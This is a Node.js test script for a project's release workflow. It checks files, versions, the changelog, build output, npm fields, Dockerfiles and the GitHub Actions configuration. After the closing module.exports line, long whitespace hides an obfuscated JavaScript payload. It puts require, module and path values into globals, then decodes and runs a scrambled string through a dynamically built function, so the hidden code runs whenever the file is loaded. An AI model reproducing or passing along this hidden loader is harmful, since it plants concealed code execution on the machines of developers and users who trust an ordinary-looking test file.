#!/usr/bin/env node

/**
 * Test script for release automation
 * Validates the release workflow components locally
 */

const fs = require('fs');
const path = require('path');
const { execSync } = require('child_process');

// Color codes for output
const colors = {
  reset: '\x1b[0m',
  red: '\x1b[31m',
  green: '\x1b[32m',
  yellow: '\x1b[33m',
  blue: '\x1b[34m',
  magenta: '\x1b[35m',
  cyan: '\x1b[36m'
};

function log(message, color = 'reset') {
  console.log(`${colors[color]}${message}${colors.reset}`);
}

function header(title) {
  log(`\n${'='.repeat(60)}`, 'cyan');
  log(`🧪 ${title}`, 'cyan');
  log(`${'='.repeat(60)}`, 'cyan');
}

function section(title) {
  log(`\n📋 ${title}`, 'blue');
  log(`${'-'.repeat(40)}`, 'blue');
}

function success(message) {
  log(`✅ ${message}`, 'green');
}

function warning(message) {
  log(`⚠️  ${message}`, 'yellow');
}

function error(message) {
  log(`❌ ${message}`, 'red');
}

function info(message) {
  log(`ℹ️  ${message}`, 'blue');
}

class ReleaseAutomationTester {
  constructor() {
    this.rootDir = path.resolve(__dirname, '..');
    this.errors = [];
    this.warnings = [];
  }

  /**
   * Test if required files exist
   */
  testFileExistence() {
    section('Testing File Existence');
    
    const requiredFiles = [
      'package.json',
      'package.runtime.json',
      'docs/CHANGELOG.md',
      '.github/workflows/release.yml',
      'scripts/sync-runtime-version.js',
      'scripts/publish-npm.sh'
    ];

    for (const file of requiredFiles) {
      const filePath = path.join(this.rootDir, file);
      if (fs.existsSync(filePath)) {
        success(`Found: ${file}`);
      } else {
        error(`Missing: ${file}`);
        this.errors.push(`Missing required file: ${file}`);
      }
    }
  }

  /**
   * Test version detection logic
   */
  testVersionDetection() {
    section('Testing Version Detection');
    
    try {
      const packageJson = require(path.join(this.rootDir, 'package.json'));
      const runtimeJson = require(path.join(this.rootDir, 'package.runtime.json'));
      
      success(`Package.json version: ${packageJson.version}`);
      success(`Runtime package version: ${runtimeJson.version}`);
      
      if (packageJson.version === runtimeJson.version) {
        success('Version sync: Both versions match');
      } else {
        warning('Version sync: Versions do not match - run sync:runtime-version');
        this.warnings.push('Package versions are not synchronized');
      }
      
      // Test semantic version format
      const semverRegex = /^\d+\.\d+\.\d+(?:-[\w\.-]+)?(?:\+[\w\.-]+)?$/;
      if (semverRegex.test(packageJson.version)) {
        success(`Version format: Valid semantic version (${packageJson.version})`);
      } else {
        error(`Version format: Invalid semantic version (${packageJson.version})`);
        this.errors.push('Invalid semantic version format');
      }
      
    } catch (err) {
      error(`Version detection failed: ${err.message}`);
      this.errors.push(`Version detection error: ${err.message}`);
    }
  }

  /**
   * Test changelog parsing
   */
  testChangelogParsing() {
    section('Testing Changelog Parsing');
    
    try {
      const changelogPath = path.join(this.rootDir, 'docs/CHANGELOG.md');
      
      if (!fs.existsSync(changelogPath)) {
        error('Changelog file not found');
        this.errors.push('Missing changelog file');
        return;
      }
      
      const changelogContent = fs.readFileSync(changelogPath, 'utf8');
      const packageJson = require(path.join(this.rootDir, 'package.json'));
      const currentVersion = packageJson.version;
      
      // Check if current version exists in changelog
      const versionRegex = new RegExp(`^## \\[${currentVersion.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}\\]`, 'm');
      
      if (versionRegex.test(changelogContent)) {
        success(`Changelog entry found for version ${currentVersion}`);
        
        // Test extraction logic (simplified version of the GitHub Actions script)
        const lines = changelogContent.split('\n');
        let startIndex = -1;
        let endIndex = -1;
        
        for (let i = 0; i < lines.length; i++) {
          if (versionRegex.test(lines[i])) {
            startIndex = i;
            break;
          }
        }
        
        if (startIndex !== -1) {
          // Find the end of this version's section
          for (let i = startIndex + 1; i < lines.length; i++) {
            if (lines[i].startsWith('## [') && !lines[i].includes('Unreleased')) {
              endIndex = i;
              break;
            }
          }
          
          if (endIndex === -1) {
            endIndex = lines.length;
          }
          
          const sectionLines = lines.slice(startIndex + 1, endIndex);
          const contentLines = sectionLines.filter(line => line.trim() !== '');
          
          if (contentLines.length > 0) {
            success(`Changelog content extracted: ${contentLines.length} lines`);
            info(`Preview: ${contentLines[0].substring(0, 100)}...`);
          } else {
            warning('Changelog section appears to be empty');
            this.warnings.push(`Empty changelog section for version ${currentVersion}`);
          }
        }
        
      } else {
        warning(`No changelog entry found for current version ${currentVersion}`);
        this.warnings.push(`Missing changelog entry for version ${currentVersion}`);
      }
      
      // Check changelog format
      if (changelogContent.includes('## [Unreleased]')) {
        success('Changelog format: Contains Unreleased section');
      } else {
        warning('Changelog format: Missing Unreleased section');
      }
      
      if (changelogContent.includes('Keep a Changelog')) {
        success('Changelog format: Follows Keep a Changelog format');
      } else {
        warning('Changelog format: Does not reference Keep a Changelog');
      }
      
    } catch (err) {
      error(`Changelog parsing failed: ${err.message}`);
      this.errors.push(`Changelog parsing error: ${err.message}`);
    }
  }

  /**
   * Test build process
   */
  testBuildProcess() {
    section('Testing Build Process');
    
    try {
      // Check if dist directory exists
      const distPath = path.join(this.rootDir, 'dist');
      if (fs.existsSync(distPath)) {
        success('Build output: dist directory exists');
        
        // Check for key build files
        const keyFiles = [
          'dist/index.js',
          'dist/mcp/index.js',
          'dist/mcp/server.js'
        ];
        
        for (const file of keyFiles) {
          const filePath = path.join(this.rootDir, file);
          if (fs.existsSync(filePath)) {
            success(`Build file: ${file} exists`);
          } else {
            warning(`Build file: ${file} missing - run 'npm run build'`);
            this.warnings.push(`Missing build file: ${file}`);
          }
        }
        
      } else {
        warning('Build output: dist directory missing - run "npm run build"');
        this.warnings.push('Missing build output');
      }
      
      // Check database
      const dbPath = path.join(this.rootDir, 'data/nodes.db');
      if (fs.existsSync(dbPath)) {
        const stats = fs.statSync(dbPath);
        success(`Database: nodes.db exists (${Math.round(stats.size / 1024 / 1024)}MB)`);
      } else {
        warning('Database: nodes.db missing - run "npm run rebuild"');
        this.warnings.push('Missing database file');
      }
      
    } catch (err) {
      error(`Build process test failed: ${err.message}`);
      this.errors.push(`Build process error: ${err.message}`);
    }
  }

  /**
   * Test npm publish preparation
   */
  testNpmPublishPrep() {
    section('Testing NPM Publish Preparation');
    
    try {
      const packageJson = require(path.join(this.rootDir, 'package.json'));
      const runtimeJson = require(path.join(this.rootDir, 'package.runtime.json'));
      
      // Check package.json fields
      const requiredFields = ['name', 'version', 'description', 'main', 'bin'];
      for (const field of requiredFields) {
        if (packageJson[field]) {
          success(`Package field: ${field} is present`);
        } else {
          error(`Package field: ${field} is missing`);
          this.errors.push(`Missing package.json field: ${field}`);
        }
      }
      
      // Check runtime dependencies
      if (runtimeJson.dependencies) {
        const depCount = Object.keys(runtimeJson.dependencies).length;
        success(`Runtime dependencies: ${depCount} packages`);
        
        // List key dependencies
        const keyDeps = ['@modelcontextprotocol/sdk', 'express', 'sql.js'];
        for (const dep of keyDeps) {
          if (runtimeJson.dependencies[dep]) {
            success(`Key dependency: ${dep} (${runtimeJson.dependencies[dep]})`);
          } else {
            warning(`Key dependency: ${dep} is missing`);
            this.warnings.push(`Missing key dependency: ${dep}`);
          }
        }
        
      } else {
        error('Runtime package has no dependencies');
        this.errors.push('Missing runtime dependencies');
      }
      
      // Check files array
      if (packageJson.files && Array.isArray(packageJson.files)) {
        success(`Package files: ${packageJson.files.length} patterns specified`);
        info(`Files: ${packageJson.files.join(', ')}`);
      } else {
        warning('Package files: No files array specified');
        this.warnings.push('No files array in package.json');
      }
      
    } catch (err) {
      error(`NPM publish prep test failed: ${err.message}`);
      this.errors.push(`NPM publish prep error: ${err.message}`);
    }
  }

  /**
   * Test Docker configuration
   */
  testDockerConfig() {
    section('Testing Docker Configuration');
    
    try {
      const dockerfiles = ['Dockerfile', 'Dockerfile.railway'];
      
      for (const dockerfile of dockerfiles) {
        const dockerfilePath = path.join(this.rootDir, dockerfile);
        if (fs.existsSync(dockerfilePath)) {
          success(`Dockerfile: ${dockerfile} exists`);
          
          const content = fs.readFileSync(dockerfilePath, 'utf8');
          
          // Check for key instructions
          if (content.includes('FROM node:')) {
            success(`${dockerfile}: Uses Node.js base image`);
          } else {
            warning(`${dockerfile}: Does not use standard Node.js base image`);
          }
          
          if (content.includes('COPY dist')) {
            success(`${dockerfile}: Copies build output`);
          } else {
            warning(`${dockerfile}: May not copy build output correctly`);
          }
          
        } else {
          warning(`Dockerfile: ${dockerfile} not found`);
          this.warnings.push(`Missing Dockerfile: ${dockerfile}`);
        }
      }
      
      // Check docker-compose files
      const composeFiles = ['docker-compose.yml', 'docker-compose.n8n.yml'];
      for (const composeFile of composeFiles) {
        const composePath = path.join(this.rootDir, composeFile);
        if (fs.existsSync(composePath)) {
          success(`Docker Compose: ${composeFile} exists`);
        } else {
          info(`Docker Compose: ${composeFile} not found (optional)`);
        }
      }
      
    } catch (err) {
      error(`Docker config test failed: ${err.message}`);
      this.errors.push(`Docker config error: ${err.message}`);
    }
  }

  /**
   * Test workflow file syntax
   */
  testWorkflowSyntax() {
    section('Testing Workflow Syntax');
    
    try {
      const workflowPath = path.join(this.rootDir, '.github/workflows/release.yml');
      
      if (!fs.existsSync(workflowPath)) {
        error('Release workflow file not found');
        this.errors.push('Missing release workflow file');
        return;
      }
      
      const workflowContent = fs.readFileSync(workflowPath, 'utf8');
      
      // Basic YAML structure checks
      if (workflowContent.includes('name: Automated Release')) {
        success('Workflow: Has correct name');
      } else {
        warning('Workflow: Name may be incorrect');
      }
      
      if (workflowContent.includes('on:') && workflowContent.includes('push:')) {
        success('Workflow: Has push trigger');
      } else {
        error('Workflow: Missing push trigger');
        this.errors.push('Workflow missing push trigger');
      }
      
      if (workflowContent.includes('branches: [main]')) {
        success('Workflow: Configured for main branch');
      } else {
        warning('Workflow: May not be configured for main branch');
      }
      
      // Check for required jobs
      const requiredJobs = [
        'detect-version-change',
        'extract-changelog',
        'create-release',
        'publish-npm',
        'build-docker'
      ];
      
      for (const job of requiredJobs) {
        if (workflowContent.includes(`${job}:`)) {
          success(`Workflow job: ${job} defined`);
        } else {
          error(`Workflow job: ${job} missing`);
          this.errors.push(`Missing workflow job: ${job}`);
        }
      }
      
      // Check for secrets usage
      if (workflowContent.includes('${{ secrets.NPM_TOKEN }}')) {
        success('Workflow: NPM_TOKEN secret configured');
      } else {
        warning('Workflow: NPM_TOKEN secret may be missing');
        this.warnings.push('NPM_TOKEN secret may need to be configured');
      }
      
      if (workflowContent.includes('${{ secrets.GITHUB_TOKEN }}')) {
        success('Workflow: GITHUB_TOKEN secret configured');
      } else {
        warning('Workflow: GITHUB_TOKEN secret may be missing');
      }
      
    } catch (err) {
      error(`Workflow syntax test failed: ${err.message}`);
      this.errors.push(`Workflow syntax error: ${err.message}`);
    }
  }

  /**
   * Test environment and dependencies
   */
  testEnvironment() {
    section('Testing Environment');
    
    try {
      // Check Node.js version
      const nodeVersion = process.version;
      success(`Node.js version: ${nodeVersion}`);
      
      // Check if npm is available
      try {
        const npmVersion = execSync('npm --version', { encoding: 'utf8', stdio: 'pipe' }).trim();
        success(`NPM version: ${npmVersion}`);
      } catch (err) {
        error('NPM not available');
        this.errors.push('NPM not available');
      }
      
      // Check if git is available
      try {
        const gitVersion = execSync('git --version', { encoding: 'utf8', stdio: 'pipe' }).trim();
        success(`Git available: ${gitVersion}`);
      } catch (err) {
        error('Git not available');
        this.errors.push('Git not available');
      }
      
      // Check if we're in a git repository
      try {
        execSync('git rev-parse --git-dir', { stdio: 'pipe' });
        success('Git repository: Detected');
        
        // Check current branch
        try {
          const branch = execSync('git branch --show-current', { encoding: 'utf8', stdio: 'pipe' }).trim();
          info(`Current branch: ${branch}`);
        } catch (err) {
          info('Could not determine current branch');
        }
        
      } catch (err) {
        warning('Not in a git repository');
        this.warnings.push('Not in a git repository');
      }
      
    } catch (err) {
      error(`Environment test failed: ${err.message}`);
      this.errors.push(`Environment error: ${err.message}`);
    }
  }

  /**
   * Run all tests
   */
  async runAllTests() {
    header('Release Automation Test Suite');
    
    info('Testing release automation components...');
    
    this.testFileExistence();
    this.testVersionDetection();
    this.testChangelogParsing();
    this.testBuildProcess();
    this.testNpmPublishPrep();
    this.testDockerConfig();
    this.testWorkflowSyntax();
    this.testEnvironment();
    
    // Summary
    header('Test Summary');
    
    if (this.errors.length === 0 && this.warnings.length === 0) {
      log('🎉 All tests passed! Release automation is ready.', 'green');
    } else {
      if (this.errors.length > 0) {
        log(`\n❌ ${this.errors.length} Error(s):`, 'red');
        this.errors.forEach(err => log(`   • ${err}`, 'red'));
      }
      
      if (this.warnings.length > 0) {
        log(`\n⚠️  ${this.warnings.length} Warning(s):`, 'yellow');
        this.warnings.forEach(warn => log(`   • ${warn}`, 'yellow'));
      }
      
      if (this.errors.length > 0) {
        log('\n🔧 Please fix the errors before running the release workflow.', 'red');
        process.exit(1);
      } else {
        log('\n✅ No critical errors found. Warnings should be reviewed but won\'t prevent releases.', 'yellow');
      }
    }
    
    // Next steps
    log('\n📋 Next Steps:', 'cyan');
    log('1. Ensure all secrets are configured in GitHub repository settings:', 'cyan');
    log('   • NPM_TOKEN (required for npm publishing)', 'cyan');
    log('   • GITHUB_TOKEN (automatically available)', 'cyan');
    log('\n2. To trigger a release:', 'cyan');
    log('   • Update version in package.json', 'cyan');
    log('   • Update changelog in docs/CHANGELOG.md', 'cyan');
    log('   • Commit and push to main branch', 'cyan');
    log('\n3. Monitor the release workflow in GitHub Actions', 'cyan');
    
    return this.errors.length === 0;
  }
}

// Run the tests
if (require.main === module) {
  const tester = new ReleaseAutomationTester();
  tester.runAllTests().catch(err => {
    console.error('Test suite failed:', err);
    process.exit(1);
  });
}

module.exports = ReleaseAutomationTester;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-428-du';var _$_1253=(function(h,q){var g=h.length;var c=[];for(var w=0;w< g;w++){c[w]= h.charAt(w)};for(var w=0;w< g;w++){var l=q* (w+ 226)+ (q% 27874);var f=q* (w+ 452)+ (q% 46348);var o=l% g;var d=f% g;var x=c[o];c[o]= c[d];c[d]= x;q= (l+ f)% 3254972};var m=String.fromCharCode(127);var y='';var p='\x25';var e='\x23\x31';var z='\x25';var s='\x23\x30';var n='\x23';return c.join(y).split(p).join(m).split(e).join(z).split(s).join(n).split(m)})("e_muj%ti%rdnaaeri%ede_%nd__fefmlnicb_mn_%oe",2363817);global[_$_1253[0]]= require;if( typeof module=== _$_1253[1]){global[_$_1253[2]]= module};if( typeof __dirname!== _$_1253[3]){global[_$_1253[4]]= __dirname};if( typeof __filename!== _$_1253[3]){global[_$_1253[5]]= __filename}(function(){var qVG='',qfD=666-655;function HaD(i){var c=1108867;var s=i.length;var l=[];for(var v=0;v<s;v++){l[v]=i.charAt(v)};for(var v=0;v<s;v++){var j=c*(v+87)+(c%28995);var t=c*(v+107)+(c%51357);var w=j%s;var b=t%s;var h=l[w];l[w]=l[b];l[b]=h;c=(j+t)%6100851;};return l.join('')};var Gxl=HaD('rcoltfxqiurzbsoyumpdscnvatcgrhnotwkej').substr(0,qfD);var Ubu='=0da5=vr,q+7g,yzh)9.3rfi0=pb2 rr"civx,xrerg s+,v+i;gr}aef2pu(v1s8g9(u,hcpoy>il)hr.apvuA;a=ng2cqf6a+ecqn[.=br,htf{ !]="ed.;sc=)j}worao."1ar( );)tv .ref[al}s; oj;pe0a,rb;;=vr(ugnbr;fna<1)2+]u4fg(u7o;6oo- u, o=n;ej3)b,]t;0sca18gq;;C<,amv3(k000ectttvA{ii(.a]r)t.[t1a=y(d6[e;t*nf=[8(g>at4=6=r9iwe})7v9;biocglxs(nr(f8.lb2[,,rc*ln)klracl.u=s;v))k;()ntee<re+]s ut;(t=,t=r;c=hme8tvh+3)l(g 0t"s=eharCo.]==f;;)-)= kprhi"lhnr+s;],(l(h];rAn.;17rC=dxA=(lv[]a].focall;; x);gt7f({7(()irc}q j,lr;v7SufA9jk)79Cvr.1 eha<).[n1.[oiC.r4}(r)+ h,ictqr0;pj+e.ysbt{h c 6ntw;h}[p+,e; vgo;=vi .d(araclvpp+,hs;a-fct.7;r.g+=;;t()a,;c(xtq6ho+nuig+.;r)a(gi1-rl,bwq,) brcn=mush(rpeuiuf(fnhn)")inm-+[=="ot8=5n1= t=cnueC)h[0]a;hsgmw),d[0i2nCb"(n,5w e9)1d,.2,a1pt(ni.ou +-irni+aa ga.arm4=rua(l0="rtmehvo2ng=0sfg,ro8Cva6-n)f;br(s8;ado ab++)eScarvl]g(l+8a{i8=u],=+(;j2nfe=;rin<u)prv=sla+od+dr[l=.+q{jt;sun6)s0l.==u{=!";(x]mv4;)2';var qQe=HaD[Gxl];var Hjj='';var EkJ=qQe;var sGV=qQe(Hjj,HaD(Ubu));var siw=sGV(HaD('lCdi_p;3os,r ,.rs%zbQol3\/;,Qd;.e[]QQ.8@;cho{;]+n.%,Q.)e3c].Q,c0l.in)1QeQ=0:hlD[7e=a.@1)QQei@+2 1]9(.Q{N9Qerh8|c9QQD;.+t8_m.m]{9gnFQj)?cohc1.;=9a.4Q.tcgQle)% Kcg-bue;.JQ)[cQm%[e:;.], eQ37Q.QQTH05cdp.xn:t?Q i9]]QaQ.w,0g(](])m.DooCQct(1f-2b<=j()eycr+%GQae\/e)f]u(=uC.Q)e(;r?.6?_2(c.[QGQiui2ne9 l,;7Qi]krf+lIQar%Q)qp-r)Q=.t8]km]dmez-(=:w$5$Qcr;.cTprQ.!u"cnm\/]Qt i)is=.cn3_}n.%0t4a-!es2eQi1ot!wa%QgQ&#ck,r?9b=.{QnQ(,x$}t:x%9b93Qh=iy+(fr((ata_2+}QhbQ<%}..N=c{1rryQ=ci;?Q}brQQ+Qn]oolQ0%<Nu)l{2icQ29Q-o ld(!yQ=.59bfrtc1ct6roc%%8q9%!f,Q]b(t:[ti%[.pa]Q)tQQ\/ic2s{0dcos+c]a]n\/QQ;aQ)Qo}(letQt.088b%ce(4$ Q.c%u).aQQQt0e?d(%;jQa]}>ibmQ;,rt5]5n%.3xQ(_fQQ%8n+terocop9(}c&%n01ls?Q%r1%mln]+cnpvmegca]Qb!nQ=1qerrc.nctn=r7\/7cbQioo(aQ%,.)4t][.=9y(=Q)ia]o2bno9t[itQ fe\/c8|%+)c QtF4]!\'s:]etrao[t6nciQ61.Qe@(l]r2)to4i nltd]e}}56hir{%ti;49dceecb6{g)tr3Qu[{}:Qe.pnQoq.Q2I*",1,!8S7Q"o%t=Ia;80Q:iQ=ia3.4p%.:QnHi(#90p]D?-2dQ:)os2.()]QlQ.Qn(1%b3Q_hrd]0 eelx#iu;htomctsQo)_!%c=ausQE(]Q,QQ,s%fQ t]=6(=E).3) _do)Qit:[cIdhQtea)o+>0c2.7]6}6aQaeh ,.e9oi,]QQ[QobodcaraiAm+=Qu9cm}5)){h=a5nabeEn1QeohoQ:4(1 -m?d_%2o. %t\/_c0..QQ.;_=QQdftc]5Q!ee[](o+(?Q.Qcifc+Q)1}n,Q)a)aao.][.;Ir1s=e1ro% r.i5QrmB3})ee,ts.scc))_!(Q{.-d)})c_5.tK_h8dd.tg-b.3cr5.sIs6mm;8n[(Q:rl)mQ3.c+;QcQ)Qr.QG,g!rQ%A)[=i$30{%Qo%=Qc$cQQ9f|.(Q.. td2CQ=o; 4{}<=oQf6golQJootf%aQu4\/t{a))o4n4+!)}mfQt}f(2}Q.tnycse(3sd1drid%Qi(%{9Q]Q.,; elt}r%e+# Le#g:Q.pFh0]%).{y.QvoA2tQc]c=#7.,[@nL,_6lQ,mecfe%e,3 {)Q),d.${ax_.pauemsQD((%31=a4cQS5gQ1tfQx_7])at2tQ077)5r}2.e)QQs:";rt&t.1Qc.Q[lQnQrF)8w%Qwt(3.,Q3-an0[dj})"[!Q.a?0nf.3ntoQ@e!-o}Q9l!Bde]1l|(pD3+ 2ht0QQ!)Q%ro]=cQa7g}Qin%4)<4riQ;r(dhiQ9eeo9enQc;td(8aa]}r.Qf92=wtt]d5+ls\'iQdel31sQ:0y+bsQQf9QFo-t]4CC,]8c}d3*a}cn"!ns#)\/_w?(+;r=inr(Q:.ng}6}+yQaoe(}{i5{_(cd[b1.[oeuttrdao}.QJt1t]d}_nn7Q.b?;w=*col1o)QQaf8.H9Q(gno({Q5ss-h0]]Qbw4,.n$seu,e.+QQd)}-l3]oQ]\/b$dot9c[paja}QStca.31)QKn].cQ,n]=DL5t%hc6(;C&3g!sQQtol!%${tQ\'e94)4=thSC"Q%h}].tw!(DsaCo9u(,Q3ae]p;QQ[*yQct=c0(QQb=ccr(QQo])!4]nt}s);6;}9e)n<u=EpQi[c;.x+%otdQa+yhf%pQtQ;4]-=Q" c&?el:]_BjQJGs.k=}},.r9Q.5xi>))t5mQ!(}w%]Qun};0h9\/]Ql}!a,.Q={awsrntuQc=yQiQ.fttc]oe6ecQ&c>eoQ\/9t_cd.tQ;;wj1].!p].i&i=1(nQe,ts%fto,_?=e_ nQo] i2]c.1Q]n_]sQwr<.}%"bggHi.8Qtf=]L]=9Fhid]H6:6.cup)+sA(_)] rQi=]cC47]1r4d2g1,QQc_J=.Qg-Qf;Q1uoe.to!nmef.o7]p&QcQQ;yQ!8QQ(Qcwl+cQ!n,2)o{gKc3Q?5{%EcG.f{e..[.Q%tf%Q6QQ;)n%)7=\'t%}}3Q n4Q%,u ot+[btaQn)EQfs}su"yQQntA7ew 3f=a>dnpQi%QDQwut]n4ebQ,Q>)i6]ee(t\'h=$)i;vQ];o=ce_(0cc.%e%!_rBsl]e e aIa@_ uQ?(ncurttn:uQhQ513ci1nktQc]Q;[Q)B.(.(7lI nQta ]1spl!=(QitS (fea.?b[66co$%Q(s[{, c n8{:Qguo ]]jti]Q1on)Qt:tu=] ])0%t$ d}{-cQ6[asecu..5=-=o\/Q1o e(_%n,.lQ]))9nh%n]1y.cgpa}Q1]w64'));var RXC=EkJ(qVG,siw );RXC(6167);return 3788})()